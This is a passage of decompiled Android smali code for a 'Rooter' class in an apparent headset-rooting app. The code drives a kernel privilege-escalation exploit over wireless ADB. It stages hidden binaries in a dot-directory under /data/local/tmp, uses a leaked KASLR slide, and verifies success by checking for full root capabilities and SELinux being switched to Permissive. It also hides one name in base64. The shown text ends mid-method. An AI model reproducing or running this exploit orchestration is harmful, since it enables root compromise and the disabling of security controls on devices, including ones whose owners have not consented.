.class final Lcom/kaizo/lol/Rooter;
.super Ljava/lang/Object;
.source "Rooter.java"


# annotations
.annotation system Ldalvik/annotation/MemberClasses;
    value = {
        Lcom/kaizo/lol/Rooter$Result;,
        Lcom/kaizo/lol/Rooter$Listener;,
        Lcom/kaizo/lol/Rooter$AlreadyRoot;,
        Lcom/kaizo/lol/Rooter$Warn;
    }
.end annotation


# static fields
.field static final ASSETS:[Ljava/lang/String;

.field private static final BOOT_MARKER:Ljava/lang/String; = "/data/local/tmp/.sx7k/sxb"

.field private static final DIR:Ljava/lang/String; = "/data/local/tmp/.sx7k"

.field private static final EXECUTABLE:[Ljava/lang/String;

.field private static final EXPLOIT_LOG:Ljava/lang/String; = "/data/local/tmp/.sx7k/sxexp"

.field private static final LEGACY_FILES:Ljava/lang/String;

.field private static final MARK:Ljava/util/regex/Pattern;

.field private static final MAX_SLIDE:J

.field private static final MAX_TRIES:I = 0x5

.field static final MGR_RE:Ljava/lang/String;

.field private static final OLD_NAME:Ljava/lang/String;

.field private static final PROBE:Ljava/lang/String; = "sxq"

.field private static final PROBE_CMD:Ljava/lang/String; = "./sxq"

.field private static final PROOF_GREP:Ljava/lang/String; = "grep -E \'^(KASLR_LOGCAT|KASLR slide=|STAGE1_HIT|STAGE1_LEAK|STAGE2_PREP_HIT|STAGE2_FINAL_ARMED|STAGE2_FINAL_HIT|ROOT_RESULT|===== groot payload bridge =====|GROOT_BRIDGE_START|BRIDGE_PID=|uid=0\\(root\\)|BRIDGE_ENFORCE_RAW=|BRIDGE_ENFORCE_AFTER_RAW=|BRIDGE_GETENFORCE=|BRIDGE_GETENFORCE_AFTER=|BRIDGE_CONTEXT=|SESSION_RC=|HIDE_RC=|CapInh:|CapPrm:|CapEff:|CapBnd:|CapAmb:|GROOT_BRIDGE_DONE|EXPLOIT_RC=)\' /data/local/tmp/.sx7k/sxexp 2>/dev/null"

.field private static final RUNNER:Ljava/lang/String; = "sxr"

.field private static final RUNNER_CMD:Ljava/lang/String; = "./sxr"

.field private static final SHA_LINE:Ljava/util/regex/Pattern;

.field private static final SLIDE_MASK:J = 0x1fffffL

.field private static final STAMP:Ljava/util/regex/Pattern;

.field private static final TMP:Ljava/lang/String; = "/data/local/tmp"

.field private static final VERIFY_TRIES:I = 0x3

.field private static final X28:Ljava/util/regex/Pattern;

.field private static volatile leftover:Ljava/lang/String;


# direct methods
.method static constructor <clinit>()V
    .locals 26

    .line 66
    const-string v0, "3f0000000000"

    const/16 v1, 0x10

    invoke-static {v0, v1}, Ljava/lang/Long;->parseUnsignedLong(Ljava/lang/String;I)J

    move-result-wide v0

    sput-wide v0, Lcom/kaizo/lol/Rooter;->MAX_SLIDE:J

    .line 82
    new-instance v0, Ljava/lang/String;

    .line 83
    const-string v1, "bWFnaXNr"

    const/4 v2, 0x0

    invoke-static {v1, v2}, Landroid/util/Base64;->decode(Ljava/lang/String;I)[B

    move-result-object v1

    invoke-direct {v0, v1}, Ljava/lang/String;-><init>([B)V

    sput-object v0, Lcom/kaizo/lol/Rooter;->OLD_NAME:Ljava/lang/String;

    .line 86
    sget-object v0, Lcom/kaizo/lol/Rooter;->OLD_NAME:Ljava/lang/String;

    sget-object v1, Lcom/kaizo/lol/Rooter;->OLD_NAME:Ljava/lang/String;

    sget-object v2, Lcom/kaizo/lol/Rooter;->OLD_NAME:Ljava/lang/String;

    sget-object v3, Lcom/kaizo/lol/Rooter;->OLD_NAME:Ljava/lang/String;

    sget-object v4, Lcom/kaizo/lol/Rooter;->OLD_NAME:Ljava/lang/String;

    sget-object v5, Lcom/kaizo/lol/Rooter;->OLD_NAME:Ljava/lang/String;

    sget-object v6, Lcom/kaizo/lol/Rooter;->OLD_NAME:Ljava/lang/String;

    new-instance v7, Ljava/lang/StringBuilder;

    invoke-direct {v7}, Ljava/lang/StringBuilder;-><init>()V

    const-string v8, "su su.sxold su.sxnew session.sh guard.sh groot_hide.sh groot_sync.sh singularity_"

    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v7

    invoke-virtual {v7, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v7, ".sh groot_boot_marker groot_exploit.log groot_kaslr.log groot_probe groot_run session.log rootbeer_result rootbeer_payload_result rootbeer_guard.log rootbeer_guard.pid rootbeer_guard_policy.sql rootbeer_policy.sql rootbeer_daemon.log rootbeer_daemon.sock rootbeer_daemon.pid rootbeer_daemon_guard.sh rootbeer_session.log librootbeer_su.so asuid submount fixdir rb_daemon rb_su kugel.log kugel.log.prev kugel_q2 ks.log ks_q2.log vec_monitor.log vec_monitor.done sl_"

    invoke-virtual {v0, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "64 sl_"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "boot sl_"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "init sl_"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "policy sl_busybox sl_stub.apk sl_addon.d.sh sl_app_functions.sh sl_boot_patch.sh sl_util_functions.sh sl_module_installer.sh sl_uninstaller.sh sl_mnt_err sl_preinit_out sl_pol_out sl_pfd_err sl_result sl_pm_out sl_"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "_extract .sl_"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "_extract su.rootbeer-new su.rootbeer-bak"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    sput-object v0, Lcom/kaizo/lol/Rooter;->LEGACY_FILES:Ljava/lang/String;

    .line 106
    sget-object v0, Lcom/kaizo/lol/Rooter;->OLD_NAME:Ljava/lang/String;

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const-string v2, "\'"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "|kernelsu|ksunext|sukisu|apatch|supersu|superuser|kingroot|singularity|raspsu|relapse|(^|\\.)kumper(\\.|$)|com\\.kumper\\.stub|com\\.singularity\\.kumper|kingo\\.root|(^|\\.)ksu(\\.|$)|^(tir\\.am\\.isu|com\\.noshufou\\.android\\.su)$\'"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    sput-object v0, Lcom/kaizo/lol/Rooter;->MGR_RE:Ljava/lang/String;

    .line 111
    const-string v0, ""

    sput-object v0, Lcom/kaizo/lol/Rooter;->leftover:Ljava/lang/String;

    .line 114
    const-string v24, "sl_module_installer.sh"

    const-string v25, "sl_uninstaller.sh"

    const-string v1, "groot_probe"

    const-string v2, "groot_run"

    const-string v3, "groot_payload.sh"

    const-string v4, "groot_hide.sh"

    const-string v5, "session.sh"

    const-string v6, "singularity_runtime.sh"

    const-string v7, "guard.sh"

    const-string v8, "librootbeer_su.so"

    const-string v9, "asuid"

    const-string v10, "submount"

    const-string v11, "fixdir"

    const-string v12, "rb_daemon"

    const-string v13, "rb_su"

    const-string v14, "sl_core64"

    const-string v15, "sl_coreboot"

    const-string v16, "sl_coreinit"

    const-string v17, "sl_corepolicy"

    const-string v18, "sl_busybox"

    const-string v19, "sl_stub.apk"

    const-string v20, "sl_addon.d.sh"

    const-string v21, "sl_app_functions.sh"

    const-string v22, "sl_boot_patch.sh"

    const-string v23, "sl_util_functions.sh"

    filled-new-array/range {v1 .. v25}, [Ljava/lang/String;

    move-result-object v0

    sput-object v0, Lcom/kaizo/lol/Rooter;->ASSETS:[Ljava/lang/String;

    .line 124
    const-string v22, "sl_module_installer.sh"

    const-string v23, "sl_uninstaller.sh"

    const-string v1, "groot_probe"

    const-string v2, "groot_run"

    const-string v3, "groot_payload.sh"

    const-string v4, "groot_hide.sh"

    const-string v5, "session.sh"

    const-string v6, "singularity_runtime.sh"

    const-string v7, "guard.sh"

    const-string v8, "asuid"

    const-string v9, "submount"

    const-string v10, "fixdir"

    const-string v11, "rb_daemon"

    const-string v12, "rb_su"

    const-string v13, "sl_core64"

    const-string v14, "sl_coreboot"

    const-string v15, "sl_coreinit"

    const-string v16, "sl_corepolicy"

    const-string v17, "sl_busybox"

    const-string v18, "sl_addon.d.sh"

    const-string v19, "sl_app_functions.sh"

    const-string v20, "sl_boot_patch.sh"

    const-string v21, "sl_util_functions.sh"

    filled-new-array/range {v1 .. v23}, [Ljava/lang/String;

    move-result-object v0

    sput-object v0, Lcom/kaizo/lol/Rooter;->EXECUTABLE:[Ljava/lang/String;

    .line 132
    const-string v0, "^(\\d\\d-\\d\\d \\d\\d:\\d\\d:\\d\\d)"

    invoke-static {v0}, Ljava/util/regex/Pattern;->compile(Ljava/lang/String;)Ljava/util/regex/Pattern;

    move-result-object v0

    sput-object v0, Lcom/kaizo/lol/Rooter;->STAMP:Ljava/util/regex/Pattern;

    .line 133
    const-string v0, "x28:\\s*([0-9a-fA-F]{8,16})"

    invoke-static {v0}, Ljava/util/regex/Pattern;->compile(Ljava/lang/String;)Ljava/util/regex/Pattern;

    move-result-object v0

    sput-object v0, Lcom/kaizo/lol/Rooter;->X28:Ljava/util/regex/Pattern;

    .line 134
    const-string v0, "^([0-9a-fA-F]{64})\\s+(\\S+)$"

    invoke-static {v0}, Ljava/util/regex/Pattern;->compile(Ljava/lang/String;)Ljava/util/regex/Pattern;

    move-result-object v0

    sput-object v0, Lcom/kaizo/lol/Rooter;->SHA_LINE:Ljava/util/regex/Pattern;

    .line 135
    const-string v0, "(?m)^([A-Z_]+)=(.*)$"

    invoke-static {v0}, Ljava/util/regex/Pattern;->compile(Ljava/lang/String;)Ljava/util/regex/Pattern;

    move-result-object v0

    sput-object v0, Lcom/kaizo/lol/Rooter;->MARK:Ljava/util/regex/Pattern;

    return-void
.end method

.method private constructor <init>()V
    .locals 0

    .line 145
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    .line 146
    return-void
.end method

.method private static adb(Ljava/lang/String;I)Lcom/trinadhthatakula/wadb/WadbShellResult;
    .locals 2
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/io/IOException;
        }
    .end annotation

    .line 1256
    invoke-static {}, Lcom/kaizo/lol/Adb;->connected()Z

    move-result v0

    if-nez v0, :cond_1

    const-wide/16 v0, 0x3a98

    invoke-static {v0, v1}, Lcom/kaizo/lol/Adb;->ensureConnected(J)Z

    move-result v0

    if-eqz v0, :cond_0

    goto :goto_0

    .line 1257
    :cond_0
    new-instance p0, Ljava/io/IOException;

    const-string p1, "No ADB shell. Turn on Wireless debugging on the headset, then press Root again."

    invoke-direct {p0, p1}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw p0

    .line 1259
    :cond_1
    :goto_0
    invoke-static {p0, p1}, Lcom/kaizo/lol/Adb;->shell(Ljava/lang/String;I)Lcom/trinadhthatakula/wadb/WadbShellResult;

    move-result-object p0

    return-object p0
.end method

.method private static between(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    .locals 2

    .line 1212
    invoke-static {p1}, Ljava/util/regex/Pattern;->quote(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p1

    invoke-static {p2}, Ljava/util/regex/Pattern;->quote(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p2

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const-string v1, "(?s)"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p1

    const-string v0, "\\n(.*?)\\n?"

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p1

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p1

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-static {p1}, Ljava/util/regex/Pattern;->compile(Ljava/lang/String;)Ljava/util/regex/Pattern;

    move-result-object p1

    invoke-virtual {p1, p0}, Ljava/util/regex/Pattern;->matcher(Ljava/lang/CharSequence;)Ljava/util/regex/Matcher;

    move-result-object p0

    .line 1213
    invoke-virtual {p0}, Ljava/util/regex/Matcher;->find()Z

    move-result p1

    if-eqz p1, :cond_0

    const/4 p1, 0x1

    invoke-virtual {p0, p1}, Ljava/util/regex/Matcher;->group(I)Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p0

    goto :goto_0

    :cond_0
    const-string p0, ""

    :goto_0
    return-object p0
.end method

.method private static checkCleanState(Ljava/lang/String;Ljava/util/Map;Ljava/lang/String;Lcom/kaizo/lol/Rooter$Listener;)V
    .locals 4
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "(",
            "Ljava/lang/String;",
            "Ljava/util/Map<",
            "Ljava/lang/String;",
            "Ljava/lang/String;",
            ">;",
            "Ljava/lang/String;",
            "Lcom/kaizo/lol/Rooter$Listener;",
            ")V"
        }
    .end annotation

    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/io/IOException;
        }
    .end annotation

    .line 554
    const-string v0, "ENFORCE"

    invoke-interface {p1, v0}, Ljava/util/Map;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v1

    const-string v2, "Enforcing"

    invoke-virtual {v2, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_4

    const-string v1, "ENFORCE_RAW"

    invoke-interface {p1, v1}, Ljava/util/Map;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v1

    const-string v2, "1"

    invoke-virtual {v2, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_4

    .line 558
    const-string v0, "PROCS_BEGIN"

    const-string v1, "PROCS_END"

    invoke-static {p0, v0, v1}, Lcom/kaizo/lol/Rooter;->between(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object p0

    const-string v0, "\n"

    invoke-virtual {p0, v0}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;

    move-result-object p0

    array-length v0, p0

    const/4 v1, 0x0

    :goto_0
    if-ge v1, v0, :cond_1

    aget-object v2, p0, v1

    .line 559
    const-string v3, "./sxr"

    invoke-virtual {v2, v3}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v3

    if-nez v3, :cond_0

    const-string v3, "./sxq"

    invoke-virtual {v2, v3}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v2

    if-nez v2, :cond_0

    .line 558
    add-int/lit8 v1, v1, 0x1

    goto :goto_0

    .line 560
    :cond_0
    new-instance p0, Ljava/io/IOException;

    const-string p1, "Another Kaizoku probe or exploit is already running. Wait, or restart the headset."

    invoke-direct {p0, p1}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw p0

    .line 563
    :cond_1
    const-string p0, "APP_BOOT_MARKER"

    invoke-interface {p1, p0}, Ljava/util/Map;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object p0

    invoke-virtual {p2, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-eqz p0, :cond_3

    .line 564
    invoke-static {p1}, Lcom/kaizo/lol/Rooter;->previousAttemptProblem(Ljava/util/Map;)Ljava/lang/String;

    move-result-object p0

    .line 565
    invoke-virtual {p0}, Ljava/lang/String;->isEmpty()Z

    move-result p1

    if-eqz p1, :cond_2

    .line 569
    const-string p0, "  The last try on this boot failed cleanly. Kaizoku will try again."

    invoke-static {p3, p0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    goto :goto_1

    .line 566
    :cond_2
    new-instance p1, Ljava/io/IOException;

    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2}, Ljava/lang/StringBuilder;-><init>()V

    const-string p3, "Kaizoku already tried on this boot and "

    invoke-virtual {p2, p3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p2

    invoke-virtual {p2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    const-string p2, " Restart the headset before a new try."

    invoke-virtual {p0, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-direct {p1, p0}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw p1

    .line 571
    :cond_3
    :goto_1
    return-void

    .line 555
    :cond_4
    new-instance p0, Ljava/io/IOException;

    invoke-interface {p1, v0}, Ljava/util/Map;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object p1

    check-cast p1, Ljava/lang/String;

    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2}, Ljava/lang/StringBuilder;-><init>()V

    const-string p3, "SELinux is \'"

    invoke-virtual {p2, p3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p2

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p1

    const-string p2, "\'. Restart the headset and try again from a fresh boot."

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p1

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-direct {p0, p1}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw p0
.end method

.method private static checkNotRooted(Ljava/util/Map;Lcom/kaizo/lol/Rooter$Listener;)V
    .locals 0
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "(",
            "Ljava/util/Map<",
            "Ljava/lang/String;",
            "Ljava/lang/String;",
            ">;",
            "Lcom/kaizo/lol/Rooter$Listener;",
            ")V"
        }
    .end annotation

    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/io/IOException;,
            Lcom/kaizo/lol/Rooter$AlreadyRoot;
        }
    .end annotation

    .line 541
    invoke-static {p0}, Lcom/kaizo/lol/Rooter;->rootActive(Ljava/util/Map;)Z

    move-result p0

    if-nez p0, :cond_0

    .line 545
    return-void

    .line 542
    :cond_0
    const-string p0, "Root is already active on this boot."

    invoke-static {p1, p0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 543
    new-instance p0, Lcom/kaizo/lol/Rooter$AlreadyRoot;

    const/4 p1, 0x0

    invoke-direct {p0, p1}, Lcom/kaizo/lol/Rooter$AlreadyRoot;-><init>(Lcom/kaizo/lol/Rooter$AlreadyRoot-IA;)V

    throw p0
.end method

.method private static checkProof(Ljava/lang/String;J)V
    .locals 3
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/io/IOException;
        }
    .end annotation

    .line 994
    if-eqz p0, :cond_7

    invoke-virtual {p0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_7

    .line 997
    const-string v0, "GROOT_BRIDGE_DONE rc=0"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    const/16 v1, 0xc

    if-eqz v0, :cond_6

    .line 1000
    const-string v0, "SESSION_RC=0"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-eqz v0, :cond_5

    .line 1003
    const-string v0, "STAGE1_LEAK"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-eqz v0, :cond_4

    const-string v0, "STAGE2_FINAL_ARMED"

    invoke-virtual {p0, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-eqz v0, :cond_4

    .line 1006
    invoke-static {p1, p2}, Lcom/kaizo/lol/Rooter;->hex(J)Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Ljava/util/regex/Pattern;->quote(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const-string v2, "(?m)^KASLR slide="

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " "

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Ljava/util/regex/Pattern;->compile(Ljava/lang/String;)Ljava/util/regex/Pattern;

    move-result-object v0

    invoke-virtual {v0, p0}, Ljava/util/regex/Pattern;->matcher(Ljava/lang/CharSequence;)Ljava/util/regex/Matcher;

    move-result-object v0

    invoke-virtual {v0}, Ljava/util/regex/Matcher;->find()Z

    move-result v0

    if-eqz v0, :cond_3

    .line 1009
    const-string p1, "CapEff:\\s*000001ffffffffff"

    invoke-static {p1}, Ljava/util/regex/Pattern;->compile(Ljava/lang/String;)Ljava/util/regex/Pattern;

    move-result-object p1

    invoke-virtual {p1, p0}, Ljava/util/regex/Pattern;->matcher(Ljava/lang/CharSequence;)Ljava/util/regex/Matcher;

    move-result-object p1

    invoke-virtual {p1}, Ljava/util/regex/Matcher;->find()Z

    move-result p1

    if-eqz p1, :cond_2

    .line 1012
    const-string p1, "(?m)^BRIDGE_ENFORCE_RAW=0$"

    invoke-static {p1}, Ljava/util/regex/Pattern;->compile(Ljava/lang/String;)Ljava/util/regex/Pattern;

    move-result-object p1

    invoke-virtual {p1, p0}, Ljava/util/regex/Pattern;->matcher(Ljava/lang/CharSequence;)Ljava/util/regex/Matcher;

    move-result-object p1

    invoke-virtual {p1}, Ljava/util/regex/Matcher;->find()Z

    move-result p1

    if-eqz p1, :cond_1

    .line 1015
    const-string p1, "(?m)^BRIDGE_GETENFORCE_AFTER=Permissive$"

    invoke-static {p1}, Ljava/util/regex/Pattern;->compile(Ljava/lang/String;)Ljava/util/regex/Pattern;

    move-result-object p1

    invoke-virtual {p1, p0}, Ljava/util/regex/Pattern;->matcher(Ljava/lang/CharSequence;)Ljava/util/regex/Matcher;

    move-result-object p0

    invoke-virtual {p0}, Ljava/util/regex/Matcher;->find()Z

    move-result p0

    if-eqz p0, :cond_0

    .line 1018
    return-void

    .line 1016
    :cond_0
    new-instance p0, Ljava/io/IOException;

    const-string p1, "SELinux is not Permissive after the root session."

    invoke-direct {p0, p1}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw p0

    .line 1013
    :cond_1
    new-instance p0, Ljava/io/IOException;

    const-string p1, "SELinux was not made permissive by the write."

    invoke-direct {p0, p1}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw p0

    .line 1010
    :cond_2
    new-instance p0, Ljava/io/IOException;

    const-string p1, "The root script did not get the full capability set."

    invoke-direct {p0, p1}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw p0

    .line 1007
    :cond_3
    new-instance p0, Ljava/io/IOException;

    invoke-static {p1, p2}, Lcom/kaizo/lol/Rooter;->hex(J)Ljava/lang/String;

    move-result-object p1

    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2}, Ljava/lang/StringBuilder;-><init>()V

    const-string v0, "The exploit did not use the slide from the fresh probe ("

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p2

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p1

    const-string p2, ")."

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p1

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-direct {p0, p1}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw p0

    .line 1004
    :cond_4
    new-instance p0, Ljava/io/IOException;

    const-string p1, "The exploit log is missing its stage markers."

    invoke-direct {p0, p1}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw p0

    .line 1001
    :cond_5
    new-instance p1, Ljava/io/IOException;

    invoke-static {p0, v1}, Lcom/kaizo/lol/Rooter;->tail(Ljava/lang/String;I)Ljava/lang/String;

    move-result-object p0

    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2}, Ljava/lang/StringBuilder;-><init>()V

    const-string v0, "The root session finished with an error. Last device output:\n"

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p2

    invoke-virtual {p2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-direct {p1, p0}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw p1

    .line 998
    :cond_6
    new-instance p1, Ljava/io/IOException;

    invoke-static {p0, v1}, Lcom/kaizo/lol/Rooter;->tail(Ljava/lang/String;I)Ljava/lang/String;

    move-result-object p0

    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2}, Ljava/lang/StringBuilder;-><init>()V

    const-string v0, "The exploit or its root script did not finish cleanly. Last device output:\n"

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p2

    invoke-virtual {p2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-direct {p1, p0}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw p1

    .line 995
    :cond_7
    new-instance p0, Ljava/io/IOException;

    const-string p1, "No output came back from the exploit."

    invoke-direct {p0, p1}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw p0
.end method

.method private static chmodLines(Lcom/kaizo/lol/Profile;)Ljava/lang/String;
    .locals 6

    .line 803
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "cd /data/local/tmp/.sx7k || exit 1\nchmod 755"

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 804
    sget-object v1, Lcom/kaizo/lol/Rooter;->EXECUTABLE:[Ljava/lang/String;

    array-length v2, v1

    const/4 v3, 0x0

    :goto_0
    if-ge v3, v2, :cond_0

    aget-object v4, v1, v3

    .line 805
    const/16 v5, 0x20

    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    move-result-object v5

    invoke-static {p0, v4}, Lcom/kaizo/lol/Rooter;->deviceName(Lcom/kaizo/lol/Profile;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v4

